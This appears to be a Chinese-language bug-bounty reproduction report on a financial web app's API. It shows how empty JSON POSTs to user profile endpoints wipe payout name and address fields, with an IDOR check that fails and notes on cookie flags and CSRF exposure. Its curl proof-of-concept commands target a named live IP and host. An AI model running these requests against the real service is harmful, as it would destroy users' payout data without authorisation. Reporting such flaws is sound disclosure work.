# 前置条件
1. 一个**自建低权账号**：`POST /api/signUp`（无邮箱验证，用 example/invalid.test 域，别打真实用户）。
2. 该账号的 `sid` 会话：`POST /api/auth/signIn` 获取。
3. 全程 `curl -sk --noproxy '*'` 直连（该站走平台 mitm 代理会 502；本目标直连 16.18.52.119:443 正常）。
4. 串行 ≤1 req/s。

# 路由存在性（方法矩阵铁证）
同一路径四种方法的响应形态：

| 方法 | /api/user/custom/name | 说明 |
|---|---|---|
| GET | `200 \| 120B \| {"code":404,"message":"Route not found"}` | 未注册 |
| PUT | 同上 120B | 未注册 |
| PATCH | 同上 120B | 未注册 |
| **POST** | `200 \| 107B \| {"code":401,"message":null}` | **唯一注册的方法**（未带会话时的门） |

`/api/user/custom/address` 完全同构。阳性对照 `POST /api/user/password` → 同为 107B `{"code":401}`。
（注意：本族 404 是 **HTTP 200 + code:404 的 JSON 信封**，不是 HTTP 404；只看 HTTP 状态码会误判为「路由都在」。）

# 复现步骤

## ① 登录取 sid（响应头无 HttpOnly / 无 Secure / SameSite=Lax）
```bash
H='https://i.<主域>'; J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -A "$UA" -D - -c ck.txt -X POST "$H/api/auth/signIn" -H "$J" \
  --data '{"email":"<自建邮箱>","password":"<自建口令>"}'
# 200  {"code":0,"result":null,"rid":"00-...","success":true}
# Set-Cookie: sid=...; path=/; SameSite=Lax      ← 无 HttpOnly、无 Secure
```

## ② 写入前基线（custom 四项有值）
```bash
curl -sS -k --noproxy '*' -A "$UA" -b ck.txt "$H/api/user/current" -H 'Accept: application/json'
# {"code":0,"result":{"custom":{"address":"a","city":"b","country":"IE","name":"<自建名>"},
#  "email":"<自建邮箱>","id":"<uuid>"},"success":true}
```

## ③ 空 JSON 即被接受：仅 `{}` 就把 name 写成 null
```bash
curl -sS -k --noproxy '*' -A "$UA" -b ck.txt -X POST "$H/api/user/custom/name" -H "$J" --data '{}'
# 200 {"code":0,"result":{"custom":{"address":"a","city":"b","country":"IE","name":null},
#      "email":"...","id":"<uuid>","levelKyc":"NONE"},"success":true}
#       ↑ 零参数校验（缺字段不报错，直接写 null），且回显完整用户对象
```

## ④ 写 address 是**整体覆盖**语义，连带 city/country 一起清空
```bash
curl -sS -k --noproxy '*' -A "$UA" -b ck.txt -X POST "$H/api/user/custom/address" -H "$J" --data '{}'
# 200 {"code":0,"result":{"custom":{"address":null,"city":null,"country":null,"name":null},...}}
```

## ⑤ 回读确认已持久落库（不是一次性回显）
```bash
curl -sS -k --noproxy '*' -A "$UA" -b ck.txt "$H/api/user/current" -H 'Accept: application/json'
# custom 四项全 null  ⇒ 持久化，不可逆
```

## ⑥ IDOR 证否（双账号对照）
```bash
# A 的 sid + body 里的 id / userId 填 B 的 uuid
curl -sS -k --noproxy '*' -A "$UA" -b ck_A.txt -X POST "$H/api/user/custom/address" -H "$J" \
  --data '{"address":"IDOR-CANARY-7788","id":"<B的id>","userId":"<B的id>"}'
# 200，写入的仍是 A 自己（A 回读 address=IDOR-CANARY-7788）；B 回读仍全为 null
```
⇒ 身份严格按 `sid` 派生，body 中的 `id`/`userId` **被忽略**。**访问控制缺陷（IDOR）不成立**，
本条是「零校验写入 + 整体覆盖」的数据完整性/业务逻辑缺陷，别写成越权。

# 判据
| 观测 | 含义 |
|---|---|
| 同路径 GET/PUT/PATCH 120B `code:404` vs POST 107B `code:401` | 仅 POST 注册，路由存在 |
| `{}` → `code:0` 且字段变为 null | **零参数校验**（不是「只更新提供的字段」） |
| 写 address 顺带清空 city/country | 请求体是**整体覆盖**语义 |
| `/api/user/current` 回读为 null | 已持久落库 |
| A 的 sid + B 的 id 仍只改 A | 归属按 sid 派生，IDOR 不成立 |
| 响应 result 回显 email/id/levelKyc/defaultCoin | 写接口顺带回吐完整用户对象（额外信息面） |

# 常见失败原因
1. **用 GET/PUT/PATCH 试出来全是 `code:404` 就判「路由不存在」** → 错。本族 404 是 HTTP 200 + JSON 信封；必须做方法矩阵，POST 才是注册的那个。
2. **没带 sid 打 POST 得到 `code:401`** → 那是未认证门，说明路由存在（107B / `{"code":401,"message":null}`），不是不存在。
3. **`{}` 返回参数校验错误** → 该实例已修复（这就是证伪条件）；此时本结论不成立，别再往下推。
4. **回读没变** → 只看了响应回显而没有回读 `/api/user/current`；或用了不同 sid。
5. **走代理** → 该站对平台 mitm 恒 502，是本题最常见的假阴性来源；必须 `--noproxy '*'`。
6. **把它当成 IDOR 去写报告** → body 里的 id/userId 会被忽略，A 改不到 B；误判会影响报告可信度。

# 影响与利用面
- `custom.address` / `custom.name` 是提现/结算的落点字段（资金链路的核心数据结构之一）。
  「一个空 JSON 就把用户收款资料整体置空」= 以最小代价破坏资金下发落点；若提现链路存在空地址兜底
  或默认地址逻辑，即为资金流向被改写的入口。
- 接口无二次确认、无 oldPassword 类校验、无内容校验；触发即**不可逆**（无历史版本可回滚）。
- CSRF 面：`sid` Cookie **无 HttpOnly、无 Secure、SameSite=Lax**（非 Strict）。本路由只接受 POST，
  经典跨站表单 POST 在 Lax 下不带 Cookie，故不直接成立；但同站任何 output/injection 面
  （该站是 Vue3 SPA、且 Cookie 无 HttpOnly，`document.cookie` 可读）或同站重定向链均可触发。
- 定级 high 的依据：可写坏关键资金字段 + 零校验 + 回显完整用户对象。

# 诚实边界
- 使用自建低权测试账号与 A/B 双账号对照，未触碰任何真实用户数据。
- 未提交任何真实汇款地址，未做任何提现/下单操作。
- 未验证「清空后提现会打到哪个地址」——那需要真实提现链路，不在本次范围。